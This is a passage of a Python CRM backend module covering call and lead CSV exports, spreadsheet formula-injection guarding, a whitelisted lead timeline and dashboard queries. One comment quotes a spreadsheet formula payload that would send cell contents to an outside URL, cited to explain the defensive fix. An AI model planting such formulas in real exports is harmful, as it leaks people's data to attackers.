        requested=len(targets.ids) + len(targets.missing),
        changed=changed,
        unchanged=unchanged,
        failures=failures,
    )


#: The calls export's columns, in order. The number is the caller's (inbound) or the
#: person called (outbound), in full: the file exists to ring people back.
CALL_EXPORT_HEADER: tuple[str, ...] = (
    "Started (India time)",
    "Direction",
    "Number",
    "Agent",
    "Duration (seconds)",
    "Status",
    "Outcome",
    "Sentiment",
    "Summary",
)


@dataclass(frozen=True, slots=True)
class CallExport:
    csv: str
    row_count: int


async def export_calls_csv(session: AsyncSession, filters: CallFilters) -> CallExport:
    """The Calls screen's filtered list as a CSV, newest first, capped at
    `MAX_EXPORT_ROWS`. The summary is the redacted one, as on the screen: it is
    transcript-derived, and a full transcript has its own gated route."""
    where, params = call_where(filters)
    params["limit"] = MAX_EXPORT_ROWS + 1
    rows = (
        await session.execute(
            text(
                f"SELECT c.started_at, c.direction, {_INBOUND_CALLER_COLUMN}, c.to_e164, a.name, "
                "c.duration_s, c.status, c.outcome_tag, c.sentiment, c.summary, c.summary_state "
                f"FROM calls c JOIN agents a ON a.id = c.agent_id {where} "
                "ORDER BY c.started_at DESC NULLS LAST, c.id DESC LIMIT :limit"
            ),
            params,
        )
    ).all()
    if len(rows) > MAX_EXPORT_ROWS:
        raise ProblemError.business_rule(
            "call_export_too_large",
            f"This export is over the {MAX_EXPORT_ROWS:,}-call limit for a single file.",
            remediation="Pick a shorter date range or an outcome on the Calls screen and "
            "export again.",
        )
    # On a worker thread: redacting 20k summaries is ~0.45 s of CPU, which on the event
    # loop stalls every other request this process is serving.
    return CallExport(csv=await asyncio.to_thread(_calls_csv, rows), row_count=len(rows))


def _calls_csv(rows: Sequence[Any]) -> str:
    buffer = io.StringIO()
    writer = csv.writer(buffer, quoting=csv.QUOTE_ALL)
    writer.writerow([_csv_value(h) for h in CALL_EXPORT_HEADER])
    for r in rows:
        started = r[0].astimezone(IST).strftime("%Y-%m-%d %H:%M") if r[0] else ""
        number = r[2] if r[1] == "inbound" else r[3]
        writer.writerow(
            [
                _csv_value(v)
                for v in (
                    started,
                    "Incoming" if r[1] == "inbound" else "Outgoing",
                    number,
                    r[4],
                    r[5],
                    export_words.call_status(r[6]),
                    export_words.call_outcome(normalise_outcome(r[7])),
                    _sentiment_word(r[8]),
                    redacted_summary(_shown_summary(r[9], r[10])),
                )
            ]
        )
    return buffer.getvalue()


@dataclass(frozen=True, slots=True)
class LeadExport:
    """The file, and how many LEADS are in it.

    Two values rather than one string because the caller has to audit the second, and
    counting lines in the first is not the same question: a cell may legitimately hold a
    newline (`csv.QUOTE_ALL` keeps it inside the quoted field), so the file has more
    lines than it has leads exactly when somebody's name or note contains a line break.
    """

    csv: str
    row_count: int


async def export_leads_csv(
    session: AsyncSession,
    *,
    agent_id: UUID | None = None,
    status: str | None = None,
    search: str | None = None,
    assigned_to: UUID | None = None,
    field_filters: FieldFilters | None = None,
    columns: list[str] | None = None,
    more: LeadRowFilters | None = None,
) -> LeadExport:
    """CSV export with schema-driven columns (TRD §7 (e)).

    **The header IS the column chooser.** `columns` goes through
    `crm.columns.resolve` — the same function, with the same registry, that decides
    what the Leads screen renders — so "export what I am looking at" is a property of
    one resolver rather than a coincidence between two lists. There is no fixed header
    constant here any more; the one that used to live above this function was the second
    of the two lists, and it is what let the file hold `source` and `created_at` while
    the screen showed `owner` and `updated_at`. The one addition is
    `crm.columns.for_export`: Name and Phone always lead the file, then the chosen
    columns follow without repeating them.

    The row query therefore selects the SAME projection as the list (`_LEAD_COLUMNS`,
    owner join included) rather than a shorter one of its own: a column the registry can
    offer and the export cannot fetch would be a chooser entry that silently exports
    blanks.

    The phone is exported IN FULL, like every other surface now renders it (D-436) —
    but this route keeps `calls:read_raw` and its `audit_log` write regardless. A whole
    contact list in one file is a different act from reading one row on a screen, and
    the record of who took it is what makes it defensible.

    **Takes the same filters as `list_leads_page`, through the same `_lead_scope`.**
    It took `agent_id` alone, so a client who narrowed the table to `hot` and pressed
    Export downloaded every contact in the account — a difference between what the
    screen showed and what the file held, on the one route that emits a whole contact
    list as a FILE.
    Sharing the WHERE builder is what keeps the two in step as filters grow, and
    `assigned_to` is the first filter added since: it arrived here in the same change
    that added it to the list, rather than a release later.

    Bounded by `MAX_EXPORT_ROWS`: every other read in this module is paged, and this
    one builds the entire file in memory inside the request. The bound now applies to
    the FILTERED rows, which is what makes the refusal's advice ("narrow it") reachable.
    """
    fields = await lead_columns(
        session, agent_id, campaign_id=more.campaign_id if more is not None else None
    )
    available = lead_column_registry.available(fields)
    # The file always opens with Name and Phone; the screen's choice follows them.
    chosen = lead_column_registry.for_export(
        available, lead_column_registry.resolve(available, columns).columns
    )
    params: dict[str, Any] = {"limit": MAX_EXPORT_ROWS + 1}
    clauses = _lead_scope(
        params,
        search=search,
        agent_id=agent_id,
        assigned_to=assigned_to,
        field_filters=field_filters,
        more=more,
    )
    if status:
        clauses.append("l.status = :status")
        params["status"] = status
    rows = (
        await session.execute(
            text(
                f"SELECT {_LEAD_COLUMNS} "
                f"FROM leads l {_LEAD_OWNER_JOIN} WHERE {' AND '.join(clauses)} "
                # Tiebreaker for the same reason as the list — here the stakes are which
                # rows survive the LIMIT, so an unstable sort means two exports of one
                # unchanged account hand back two different sets of people.
                # Qualified `l.`, because the owner join brings a second `id` and a
                # second `created_at` into scope.
                "ORDER BY l.created_at DESC, l.id DESC LIMIT :limit"
            ),
            # One row over the cap, so hitting it is detectable without a second count.
            params,
        )
    ).all()
    if len(rows) > MAX_EXPORT_ROWS:
        raise ProblemError.business_rule(
            "lead_export_too_large",
            f"This export is over the {MAX_EXPORT_ROWS:,}-lead limit for a single file.",
            remediation=(
                "Filter by status, search, or pick one agent on the Leads screen, then "
                "export again. For everything at once, ask us for a full extract."
            ),
        )
    # The ROW COUNT is reported alongside the bytes rather than recovered from them.
    # `crm.routes.export_leads` recorded `csv_body.count("\n") - 1` in the audit row,
    # and QUOTE_ALL preserves a newline INSIDE a cell — a lead named over two lines, or
    # a transcribed note with a line break — so "how many contacts left the building"
    # was over-counted by exactly the rows a person is most likely to have pasted into.
    # An audit trail is only worth the accuracy of its numbers.
    # Rendered on a worker thread for the reason `export_calls_csv` gives.
    stages = await stage_labels(session)
    return LeadExport(
        csv=await asyncio.to_thread(_leads_csv, chosen, rows, stages), row_count=len(rows)
    )


def _leads_csv(
    chosen: Sequence[lead_column_registry.LeadColumn],
    rows: Sequence[Any],
    stages: Mapping[str, str] | None = None,
) -> str:
    buffer = io.StringIO()
    # QUOTE_ALL, because the formula guard below depends on it. OWASP's Excel
    # mitigation is a TAB prefix *inside the quoted field* — unquoted, the leading
    # tab is not reliably part of the value, and the guard stops guarding. Quoting
    # everything also removes the class of bug where a client's own comma or newline
    # shifts every column to its right, which is the same defect one layer down.
    writer = csv.writer(buffer, quoting=csv.QUOTE_ALL)
    # EVERY CELL GOES THROUGH THE GUARD, HEADER INCLUDED — the Sheets writer's rule
    # (`integrations.service._cell`), arrived at here the expensive way.
    #
    # This used to disarm the extraction cells alone, and the hole that left was the
    # `name` column beside them: `ingest.service` writes `leads.name` verbatim from a
    # web-form or Meta webhook body and `coerce_value` does not strip formula leaders
    # (`redteam_extraction_poisoning_test` pins that), so a lead named
    # `=IMPORTXML("https://…"&A1,"//x")` executed the moment a client double-clicked
    # their own export. Picking the "interesting" columns is what created the gap;
    # rendering every column the one way is what closes it and keeps it closed.
    #
    # The HEADER: extraction labels are authored text from the tenant's own schema, and
    # the export is downloaded by a client's staff — not the author. The threat is
    # thinner than the `name` column's, but a header cell is a cell and the argument for
    # exempting it is only that it is inconvenient to include.
    #
    # The other row columns, audited rather than assumed: `status` and `source` are
    # CHECK-constrained enums (`ck_leads_status_enum`, `ck_leads_source_enum`), so no
    # caller writes them today; `created_at`/`updated_at` are ISO-8601 instants and
    # `call_count` an integer counter, all of which begin with a digit; `owner` is a
    # `users.name`, which is self-registered text and therefore exactly as hostile as
    # `name`. None of the first group can lead a formula NOW — but that is a fact about
    # four constraints, not a property of the row.
    #
    # **AND THAT IS WHY THE CHOOSER CANNOT CREATE A HOLE HERE.** The guard is applied by
    # the RENDERER to every cell it is handed, not by a list of interesting columns, so
    # a column added to `crm.columns` is disarmed the moment it is selectable. Picking
    # columns to disarm is what left `name` raw for a release;
    # `tests/lead_columns_test.py::test_every_selectable_column_is_disarmed` walks the
    # registry and exports each column alone, so a future column that bypassed this
    # would fail rather than ship.
    #
    # The PHONE column changes shape: E.164 begins with `+`, a formula leader, so it is
    # tab-prefixed on every row. That is not collateral damage — `+919812345678` is a
    # formula to Excel, which evaluates it to `919812345678` and eats the country-code
    # marker. The guard makes the number arrive as the string we stored.
    writer.writerow([_csv_value(c.label) for c in chosen])
    for r in rows:
        mapping = r._mapping
        data = mapping["data"] or {}
        writer.writerow(
            [
                _csv_value(
                    _shown_lead_cell(c.key, mapping[c.row_key], stages)
                    if c.row_key is not None
                    else _json_cell(data, c.key)
                )
                for c in chosen
            ]
        )
    return buffer.getvalue()


def _shown_lead_cell(key: str, value: Any, stages: Mapping[str, str] | None = None) -> Any:
    """A fixed column's stored value as the Leads screen shows it: the stage by the
    business's own name, the source and next step in the owner's words (`crm/export_words`,
    `owner_step`), not the stored keys."""
    if key == "status":
        return export_words.lead_stage(value, stages)
    if key == "source":
        return export_words.lead_source(value)
    if key == "next_step":
        return owner_step(value) if value else None
    return value


def _sentiment_word(value: str | None) -> str | None:
    """A call's sentiment as the call log writes it (`sentimentWord`): "Positive"."""
    return value.replace("_", " ").capitalize() if value else None


def _json_cell(data: object, key: str) -> Any:
    """One extraction value out of `leads.data`, without trusting the prototype chain.

    `data` is JSONB decoded into a `dict`, and the KEY is a client's own extraction
    field name — nothing constrains it away from `items` or `keys`, and `getattr`-shaped
    lookups on a mapping are how a method ends up rendered into a cell. A plain
    `.get()` on a verified `dict` is the whole guard; the type check is there because
    a `data` column holding a JSON array or scalar is not a bug this function should
    turn into an AttributeError inside a 20,000-row loop.
    """
    if not isinstance(data, dict):
        return None
    return data.get(key)


# --- the lead timeline --------------------------------------------------------
#
# THE PAYLOAD AUDIT. `lead_events.payload` is JSONB and six producers in three
# deployables write it. Every one was read before a line of the projection below was
# written, and this is what each can hold — the list is the reason the read projects
# rather than serializing the column, and the reason a seventh producer does not
# silently join it:
#
#   type=status_change  crm.service.update_lead
#       {status}                              our own six-value enum.
#   type=assignment     crm.service.update_lead
#       {assigned_to}                         a user id, or null for an unassignment.
#                                             Never a name — see `update_lead`.
#   type=note           ingest.service._timeline (kind='blocked')
#       {kind, rule}                          `rule` is a compliance-gate rule NAME
#                                             (`dnc`, `calling_hours`), authored by us.
#   type=call           ingest.service._timeline (kind='call')
#       {kind, engine_call_id}                the ENGINE's handle for the dial — a
#                                             vendor identifier (hard rule 2), so it is
#                                             read and deliberately not emitted.
#   type=call           workers.pipeline._upsert_lead
#       {call_id, status}                     our call id + our call-status enum.
#   type=notification   workers.notifications._record_attempt
#       {call_id, channel, delivered, attempts, triggers}
#                                             `triggers` are hot-lead RULE names.
#   type=notification   workers.whatsapp._record_attempt
#       {call_id, channel, delivered, status, reason, template, attempts, triggers}
#   type=notification   workers.whatsapp._record_escalation_attempt
#       {channel, kind, campaign_id, contact_id, delivered, status, reason, template,
#        attempts}                            `reason` is an AUTHORED code and says so
#                                             at `SendResult.reason` ("never vendor
#                                             prose — a provider error string is
#                                             untrusted text that may quote the payload
#                                             we just sent it").
#
# So: no producer stores a phone number, transcript text or an extraction payload
# TODAY. That is a fact about six functions, not a property of a schemaless column, and
# hard rules 5 and 6 have to hold for the seventh. The projection is therefore a
# whitelist of KEYS, and `_code` is a second gate on the VALUES.

# What an authored code looks like: snake_case, ASCII, bounded. Free prose — the shape
# that could carry a caller's words or a vendor's echo — has capitals, spaces or
# punctuation and does not match, so a producer that one day writes an error MESSAGE
# where its siblings write an error CODE degrades to "no detail" instead of to a leak.
_AUTHORED_CODE = re.compile(r"\A[a-z][a-z0-9_]{0,63}\Z")

# How many timeline rows one request may take. A lead that has been called weekly for a
# year has ~50 events; the cap exists so a pathological row count cannot turn one page
# view into an unbounded read, and the response states `total` so the screen can say
# what it is a page OF rather than implying it holds everything.
MAX_TIMELINE_PAGE = 100

# The channel a notification went out on, in the client's words. Falls back to the
# stored code rather than to silence: an unrecognised channel is a channel we shipped
# and forgot to name here, and hiding the row would hide "we tried to tell you".
_CHANNEL_LABELS = {"email": "email", "whatsapp": "WhatsApp"}
#: Why a WhatsApp message did not go, in the owner's words, by who it was for: the owner's
#: own alert, or a follow-up to the person. Any other reason code stays off the screen (a
#: wire name is not a sentence).
_NOT_SENT_WORDS: Final[dict[bool, dict[str, str]]] = {
    False: {
        "recipient_not_opted_in": "WhatsApp alerts are not turned on for you.",
        "no_recipient": "There is no number to send it to.",
    },
    True: {
        "recipient_not_opted_in": "This person has not agreed to WhatsApp messages.",
        "no_recipient": "There is no number to send it to.",
    },
}
#: A message someone sent to the lead from the lead's menu, Pip or a Follow-up step
#: (`swipe.record_whatsapp_on_timeline`), by the rule its row names. These rows carry
#: `status` rather than the alert legs' `delivered`.
_FOLLOW_UP_NOT_SENT_WORDS: Final[dict[str, str]] = {
    "whatsapp_unanswered": "WhatsApp did not answer. Check the chat before sending it again.",
    "whatsapp_not_delivered": "WhatsApp accepted it but could not deliver it to this person.",
    "whatsapp_not_connected": "Your WhatsApp is not connected.",
    "whatsapp_no_approved_template": "None of your WhatsApp messages is approved yet.",
    "whatsapp_template_not_approved": "That message is not approved for sending.",
    "whatsapp_recipient_not_opted_in": "This person has not agreed to WhatsApp messages.",
}
_FOLLOW_UP_REFUSED_PREFIX: Final = "whatsapp_http_"
_FOLLOW_UP_BLOCKED_PREFIX: Final = "whatsapp_blocked_"


def _follow_up_not_sent_words(rule: str | None) -> str | None:
    if rule is None:
        return None
    if rule in _FOLLOW_UP_NOT_SENT_WORDS:
        return _FOLLOW_UP_NOT_SENT_WORDS[rule]
    if rule.startswith(_FOLLOW_UP_REFUSED_PREFIX):
        return "WhatsApp did not accept the message."
    if rule.startswith(_FOLLOW_UP_BLOCKED_PREFIX):
        return "This number may not be contacted right now."
    return None


def _code(payload: dict[str, Any], key: str) -> str | None:
    """A payload value that LOOKS like the authored code its producer promised."""
    value = payload.get(key)
    return value if isinstance(value, str) and _AUTHORED_CODE.match(value) else None


def _timeline_uuid(payload: dict[str, Any], key: str) -> UUID | None:
    """A payload value that is one of OUR ids, or nothing. A key holding anything else
    — including a phone number, which is what this guard is really for — is dropped."""
    value = payload.get(key)
    if not isinstance(value, str):
        return None
    try:
        return UUID(value)
    except ValueError:
        return None


def _project_event(
    event_type: str,
    payload: dict[str, Any],
    member_names: dict[UUID, str | None],
    stages: Mapping[str, str] | None = None,
) -> tuple[str, str | None, UUID | None]:
    """`(title, detail, call_id)` for one row — the ONLY place a payload is read.

    Everything returned is either prose written here or a value that passed `_code` /
    `_timeline_uuid`. Nothing is passed through, and an event this build does not
    recognise gets an honest, contentless line rather than being dropped: a client
    reading their own history must not silently lose a row because we shipped a
    producer before we shipped its copy (`attention.block_remedy` makes the same
    choice for a rule whose remedy has not been written yet).
    """
    if event_type == "status_change":
        status = _code(payload, "status")
        # Why the after-call rules moved it, in the owner's words; the call it followed is
        # linked so they can hear it (`workers/pipeline._withdraw_goal_stage`).
        why = (
            "The latest call did not reach the goal."
            if _code(payload, "reason") == "goal_not_reached"
            else "Moved after a call."
            if _code(payload, "by") == "after_call_rules"
            else None
        )
        return (
            f"Moved to {stage_name(status, stages)}" if status else "Stage changed",
            why,
            _timeline_uuid(payload, "call_id") if why else None,
        )

    if event_type == "assignment":
        owner = _timeline_uuid(payload, "assigned_to")
        if owner is None:
            return ("Owner removed", "This lead is unassigned.", None)
        name = member_names.get(owner)
        return (
            f"Assigned to {name}" if name else "Assigned",
            None if name else "The owner is no longer on this account.",
            None,
        )

    if event_type == "call":
        # Two producers, two shapes. The pipeline's row names OUR call, so the screen
        # can link to it; the ingest row names only the engine's handle, which is a
        # vendor identifier and stays inside the engine boundary (hard rule 2).
        call_id = _timeline_uuid(payload, "call_id")
        status = _code(payload, "status")
        if call_id is None:
            return ("Call placed", None, None)
        # The owner's word for the call's status ("Call no answer"), never the key.
        words = export_words.call_status(status)
        return (f"Call {words.lower()}" if words else "Call", None, call_id)

    if event_type == "note":
        if _code(payload, "kind") == "blocked":
            # The SAME FUNCTION the needs-attention queue renders through, so a client
            # reading "why was this not called?" in two places is told one thing — and
            # so the un-copied case is handled once. Both sites used to inline
            # `BLOCK_REMEDIES.get(rule, f"Blocked by the {rule} rule.")`, which is two
            # spellings of one decision AND put a wire name on a client's screen.
            rule = _code(payload, "rule") or "unknown"
            return ("Call blocked", block_remedy(rule), None)
        if _code(payload, "kind") == OWNER_NOTE_KIND:
            # The words are in `lead_notes`, read by `lead_timeline` beside this row.
            return ("Note", None, _timeline_uuid(payload, "call_id"))
        return ("Note", None, None)

    if event_type == "notification":
        channel_code = _code(payload, "channel")
        channel = _CHANNEL_LABELS.get(channel_code or "", channel_code or "a message")
        if _code(payload, "kind") == "client_follow_up":
            if _code(payload, "status") == "sent":
                return (f"Message sent by {channel}", None, None)
            return (
                f"Message not sent by {channel}",
                _follow_up_not_sent_words(_code(payload, "rule")),
                None,
            )
        escalation = _code(payload, "kind") == "campaign_escalation"
        # "Alert", never "hot-lead alert": `hot` is the platform's stage key, and a
        # business that sells nothing has no hot leads (founder, 5 Nov 2026).
        what = "Follow-up message" if escalation else "Alert to you"
        delivered = payload.get("delivered") is True
        if delivered:
            return (f"{what} sent by {channel}", None, _timeline_uuid(payload, "call_id"))
        attempts = payload.get("attempts")
        tries = f" after {attempts} attempt(s)" if isinstance(attempts, int) else ""
        reason = _code(payload, "reason")
        return (
            f"{what} not sent by {channel}",
            f"We could not deliver it{tries}."
            + (
                f" {_NOT_SENT_WORDS[escalation][reason]}"
                if reason in _NOT_SENT_WORDS[escalation]
                else ""
            ),
            _timeline_uuid(payload, "call_id"),
        )

    # A type the database allows and this build does not know — the state a deploy
    # sitting behind its own migration is in. `LeadTimelineEventOut.type` is a plain
    # string for exactly this, so the row still reaches the screen with its timestamp
    # and its actor, and the screen renders it under a neutral icon.
    return ("Activity", None, None)


async def _member_names(session: AsyncSession, user_ids: set[UUID]) -> dict[UUID, str | None]:
    """Display names for ids that belong to THIS tenant's team, and nothing else.

    Through `memberships` (force-RLS'd) rather than `users` (global, no RLS), so an id
    from another tenant — or one that was never a member — resolves to no entry and the
    projection says "no longer on this account" instead of naming a stranger. Resolved
    as one `= ANY(...)` after the page is fetched rather than as a join on `actor::text`
    inside it: the cast join is unindexable and would be evaluated before the LIMIT.
    """
    if not user_ids:
        return {}
    rows = (
        await session.execute(
            text(
                "SELECT m.user_id, u.name FROM memberships m JOIN users u ON u.id = m.user_id "
                "WHERE m.user_id = ANY(:ids)"
            ),
            {"ids": list(user_ids)},
        )
    ).all()
    return {UUID(str(row[0])): row[1] for row in rows}


async def lead_timeline(
    session: AsyncSession, lead_id: UUID, *, limit: int = 50, offset: int = 0
) -> LeadTimelineOut:
    """Everything that happened to one lead, newest first.

    The record already existed — "we called them twice, the WhatsApp was refused, the
    campaign gave up" is written by six producers — and no client could read it. This is
    that read, and it is a READ: `leads:read`, no audit row, nothing mutated.

    The lead's existence is probed separately from its events, because zero events is a
    legitimate answer for a lead nobody has touched and a missing lead is a 404. Under
    RLS both probes are already tenant-scoped, so another tenant's lead id is a 404 and
    not an empty timeline — the same answer `ProblemError.not_found` gives everywhere
    else, and deliberately indistinguishable from a lead that never existed.
    """
    exists = (
        await session.execute(
            text("SELECT 1 FROM leads WHERE id = :lid AND deleted_at IS NULL"), {"lid": lead_id}
        )
    ).first()
    if exists is None:
        raise ProblemError.not_found("Lead")

    rows = (
        await session.execute(
            text(
                "SELECT id, type, payload, actor, created_at, count(*) OVER () AS matching "
                "FROM lead_events WHERE lead_id = :lid "
                # `id DESC` for the same reason the leads list carries it: several rows
                # of one post-call pipeline run share `created_at`, and OFFSET over a
                # non-total order shows one row twice and another never.
                "ORDER BY created_at DESC, id DESC LIMIT :limit OFFSET :offset"
            ),
            {"lid": lead_id, "limit": min(limit, MAX_TIMELINE_PAGE), "offset": offset},
        )
    ).all()

    # Every id this page might have to NAME, resolved in one query: the person who acted
    # and, for an assignment, the person acted upon.
    wanted: set[UUID] = set()
    for row in rows:
        actor = _actor_uuid(row[3])
        if actor is not None:
            wanted.add(actor)
        if row[1] == "assignment":
            target = _timeline_uuid(row[2] or {}, "assigned_to")
            if target is not None:
                wanted.add(target)
    names = await _member_names(session, wanted)

    stages = await stage_labels(session) if rows else {}
    projected = [(row, _project_event(str(row[1]), row[2] or {}, names, stages)) for row in rows]
    notes = await note_bodies(
        session,
        {
            note_id
            for row in rows
            if (note_id := _owner_note_id(str(row[1]), row[2] or {})) is not None
        },
    )
    moments = await _call_moments(
        session,
        {p[2] for row, p in projected if p[2] is not None and str(row[1]) == "call"},
    )
    items: list[LeadTimelineEventOut] = []
    for row, (title, detail, call_id) in projected:
        actor = _actor_uuid(row[3])
        note_id = _owner_note_id(str(row[1]), row[2] or {})
        note = notes.get(note_id) if note_id is not None else None
        if note_id is not None and note is None:
            title = "Note removed"
        items.append(
            LeadTimelineEventOut(
                id=row[0],
                type=str(row[1]),
                occurred_at=row[4],
                actor_kind="member" if actor is not None else "system",
                actor_name=names.get(actor) if actor is not None else None,
                title=title,
                detail=detail,
                call_id=call_id,
                moments=(
                    moments.get(call_id, [])
                    if call_id is not None and str(row[1]) == "call"
                    else []
                ),
                note=(
                    TimelineNoteOut(
                        id=note.id,
                        body=note.body,
                        version=note.version,
                        author_user_id=note.author_user_id,
                        edited_at=note.edited_at,
                    )
                    if note is not None
                    else None
                ),
            )
        )
    return LeadTimelineOut(
        items=items,
        # The size of the SET, from the same pass as the rows (`count(*) OVER ()` is
        # evaluated after WHERE and before LIMIT). Never `len(items)`, which is the size
        # of the page — the distinction BUILD-LOG §52 records four defects for.
        total=int(rows[0].matching) if rows else 0,
        limit=min(limit, MAX_TIMELINE_PAGE),
        offset=offset,
    )


def _owner_note_id(event_type: str, payload: dict[str, Any]) -> UUID | None:
    """The `lead_notes` id a person's note row names, or None for any other row."""
    if event_type != "note" or _code(payload, "kind") != OWNER_NOTE_KIND:
        return None
    return _timeline_uuid(payload, "note_id")


def _actor_uuid(actor: Any) -> UUID | None:
    """`lead_events.actor` as a member id, or None for the platform.

    The column is free TEXT: the workers write the literal `'system'` and the API writes
    `str(principal.user_id)`. Anything that does not parse as a UUID is treated as the
    platform rather than as a person, which is the fail-safe direction — an unparseable
    actor rendered as "a colleague" would put a person's name on something nobody did.
    """
    if not isinstance(actor, str):
        return None
    try:
        return UUID(actor)
    except ValueError:
        return None


def _csv_value(value: Any) -> str:
    """Render ONE cell of the export a client opens in Excel — any column, any type.

    DISARMED, because the values here are caller-supplied — a name a caller dictated or
    a web form posted, a business, a note the agent transcribed — and a cell beginning
    `=`, `+`, `-` or `@` executes on open. The Sheets writer has guarded the
    byte-identical value since D-23; this path did not, and it is the one a human
    double-clicks. `core.spreadsheet_safety` holds the shared leader set, the reason the
    two paths render the fix differently, and the OWASP sources.

    It renders the whole row rather than the extraction fields alone for the reason the
    caller states: a renderer that covers some columns is a renderer whose next column
    is unguarded, and that is exactly how `name` came to sit raw beside disarmed cells.
    `datetime` is spelled out rather than left to `str()` so the export keeps its
    ISO-8601 `T` separator — `str(datetime)` writes a space, and that is a format change
    hiding inside a security fix.
    """
    if value is None:
        return ""
    if isinstance(value, bool):  # bool before int — it is a subclass
        return "yes" if value else "no"
    if isinstance(value, datetime):
        # In IST (D-709): the session runs UTC, so a bare `isoformat()` wrote 04:33 for a
        # 10:03 lead. The offset stays, so the cell is still one unambiguous instant.
        return disarm_for_csv(value.astimezone(IST).isoformat(timespec="seconds"))
    return disarm_for_csv(str(value))


# --- dashboard ----------------------------------------------------------------

DASHBOARD_DAYS = 7

# status → the class the 7-day chart counts it in. A PARTITION of
# `crm.models.CALL_STATUSES`: every status the CHECK constraint allows appears in
# exactly one class, which is what makes the four counts add to the bucket total.
# `DashboardDayOut` holds the reasoning for each class and names the UI colours it
# matches; `tests/dashboard_daily_test.py::test_the_classes_partition_...` is what
# stops a ninth status from silently unbalancing every bucket.
DAILY_CALL_CLASSES: dict[str, tuple[str, ...]] = {
    "completed": ("completed",),
    "no_answer": ("no_answer", "busy", "voicemail"),
    "failed": ("failed",),
    "in_flight": ("queued", "ringing", "in_progress"),
}

# `= ANY(:param)` rather than this module's usual `IN {TUPLE!r}` interpolation: `repr`
# of a ONE-element tuple carries a trailing comma, and `IN ('completed',)` is a SQL
# syntax error. A bound array parameter is arity-proof and needs no quoting rules.
_DAILY_CLASS_COUNTS_SQL = ", ".join(
    f"count(r.status) FILTER (WHERE r.status = ANY(:class_{name})) AS {name}"
    for name in DAILY_CALL_CLASSES
)

# The 7-day series, zero-filled, in ONE round trip. `generate_series` over the days is
# the boring documented answer to "a bucket per day whether or not it has rows", and
# the LEFT JOIN is what keeps a silent day at zero instead of absent.
#
# `count(r.status)`, never `count(*)`: on the unmatched side of a LEFT JOIN `count(*)`
# counts the day row itself and scores an empty day as 1. `calls.status` is NOT NULL,
# so counting it counts matched calls and nothing else.
#
# The `recent` bound is plain comparisons against the raw timestamptz, not against the IST
# day, so `ix_calls_tenant_started` and `ix_calls_tenant_created` can each serve one arm.
#
# A call is filed under the day of `lens.CALL_AT` (connected, else placed), the instant the
# call log filters by. On `started_at` alone a dial that ended without ringing (`started_at`
# NULL, status `failed`) was in no bucket, so "missed calls today" counted fewer calls than
# its own link (`/calls?status=missed&day=...`) listed. A call still queued with no
# `started_at` stays out: a booked campaign is not a day's traffic yet.
#
# 8 days is a deliberate SUPERSET of the 7-day window, not an off-by-one: the oldest
# bucket opens at IST midnight six days back, which is at most 6d23h59m before `now()`,
# so a 7-day bound could clip it and 8 cannot. The day join discards the surplus.
_DAILY_7D_SQL = f"""
WITH days AS (
    SELECT {IST_TODAY_SQL} - days_back AS ist_date
    FROM generate_series({DASHBOARD_DAYS - 1}, 0, -1) AS days_back
),
recent AS (
    SELECT status, ({CALL_AT} AT TIME ZONE '{IST_ZONE}')::date AS ist_date
    FROM calls c
    WHERE (
        c.started_at >= now() - interval '{DASHBOARD_DAYS + 1} days'
        OR (
            c.started_at IS NULL AND NOT c.status = ANY(:class_in_flight)
            AND c.created_at >= now() - interval '{DASHBOARD_DAYS + 1} days'
        )
    ) AND {REAL_CALL_SQL}
)
SELECT d.ist_date, count(r.status) AS total, {_DAILY_CLASS_COUNTS_SQL}
FROM days d LEFT JOIN recent r ON r.ist_date = d.ist_date
GROUP BY d.ist_date
ORDER BY d.ist_date
"""


async def dashboard(session: AsyncSession) -> DashboardOut:
    """One round trip per tile would be four round trips; these are cheap aggregates
    over an already tenant-scoped view, and the dashboard polls (D-24).

    **Test calls never count here** (`REAL_CALL_SQL`): the owner ringing their own agent is
    not business, and the stats band and the lead counts on the same screen leave them out
    by that same predicate, so a sparkline drawn from these rows matches the figure beside it.

    **The after-hours tile prefers the client's own hours.** FLOWS §3 specifies the
    `after_hours` flag as derived from the business's hours (the business profile,
    D-695); a client who has not given them gets a hardcoded 09:00-21:00
    IST window instead. That window is right only for a client who happens to keep
    those hours and wrong in both directions otherwise — it misses the late-night
    clinic's 22:30 enquiry entirely and files every Sunday walk-in at the
    Sunday-closed salon as business as usual.

    The hardcoded window survives as a FALLBACK rather than being deleted, because a
    client who has not done the intake yet would otherwise watch a working tile drop to
    zero and read it as calls being lost. What is new is that the response says which
    of the two it is (`after_hours_basis`), so the number is never silently a guess
    wearing the clothes of a fact.

    **The 7-day chart series is one query, not seven.** `daily_7d` joins a
    `generate_series` of the seven IST calendar days against the calls in that window,
    so an empty day comes back as a zero bucket from the same pass that counts the busy
    ones. Seven dated round trips would have been the same rows read seven times and
    would still have needed the zero-fill written by hand.
    """
    since_7d = datetime.now(UTC) - timedelta(days=7)

    # THE WINDOW IS ON THE STATEMENT NOW, not on three of its four columns (D-215).
    #
    # `avg_duration` was the one aggregate here with no time bound — `avg(duration_s)
    # FILTER (WHERE status = 'completed')` over the account's WHOLE history, on an
    # endpoint the dashboard polls (D-24), against a table nothing ever deletes from. No
    # index can help an aggregate that must visit every row, so the tile's cost grew with
    # the client's lifetime: 27.2 ms / 1,017 buffers at 45,000 calls, and linear from
    # there forever.
    #
    # The fix is a window, and a window REDEFINES a number the client reads, so it is
    # said out loud in three places rather than slipped in: the response field is
    # `avg_duration_s_7d`, the tile's hint says "last 7 days", and this comment says why
    # seven.
    #
    # WHY SEVEN AND NOT THIRTY. Every other bounded number on this screen is seven days —
    # `calls_7d`, `leads_new_7d`, `after_hours_captured_7d`, the `daily_7d` chart — and
    # `DashboardOut` already spells the window into each of those NAMES. A 30-day average
    # sitting between a 7-day call count and a 7-day chart would be a fourth window on a
    # screen that already carries three (today, 7 days, this month), and close enough to
    # "this month" to be read as it. The thirty-day reading of this exact statistic
    # already exists one screen over and is already bounded: `performance()` takes `days`
    # (default 30) and returns `avg_duration_s` beside the window that produced it. Two
    # windows on two screens, each labelled, is one answer per question; a second
    # unlabelled average would be two answers to one.
    #
    # Once every term is inside seven days the WHOLE statement takes the bound and
    # `ix_calls_tenant_started` (D-206) serves it: 27.2 ms / 1,017 buffers → 0.84 ms /
    # 61 buffers on the same tenant. `calls_7d` needs no FILTER, because the statement is
    # the filter. `calls_today` is not counted here: it is the chart's today bucket, below.
    counts = (
        await session.execute(
            text(
                "SELECT "
                "  count(*) AS calls_7d, "
                "  avg(duration_s) FILTER (WHERE status = 'completed') AS avg_duration, "
                # IST by name, not by a fixed offset: EXTRACT on a timestamptz renders
